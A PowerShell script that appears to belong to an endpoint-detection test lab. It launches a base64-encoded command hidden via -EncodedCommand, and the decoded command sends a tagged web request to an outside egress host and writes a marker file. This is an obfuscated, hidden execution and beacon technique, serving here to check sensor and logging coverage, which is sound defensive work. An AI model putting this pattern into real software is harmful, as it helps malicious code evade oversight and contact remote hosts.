# s03 -- encoded PowerShell (classic obfuscation/evasion signal, harmless payload).
# The decoded command only writes a marker + does a tagged egress. This exists to
# verify the sensor flags -EncodedCommand and that script-block logging (4104)
# captures the decoded content.
# Falcon/Windows: 4688 with powershell -EncodedCommand; 4104 decoded block.
. "$PSScriptRoot\..\common.ps1"
Initialize-Lab
$inner = @"
`$u='https://$EgressHost/?lab=$Tag&run=$RunId&scenario=s03';
try { Invoke-WebRequest -Uri `$u -UseBasicParsing -TimeoutSec 8 | Out-Null } catch {}
Set-Content -Path '$(Join-Path $MarkerDir 'PWNED_s03.txt')' -Value '$Tag run=$RunId scenario=s03 decoded-and-ran';
"@
$bytes = [System.Text.Encoding]::Unicode.GetBytes($inner)
$enc   = [Convert]::ToBase64String($bytes)
Write-LabLog 's03' "launching powershell -EncodedCommand (len=$($enc.Length))"
Start-Process -FilePath 'powershell.exe' -ArgumentList @('-NoProfile','-EncodedCommand',$enc) -Wait -WindowStyle Hidden
Write-LabLog 's03' 'encoded-powershell complete'
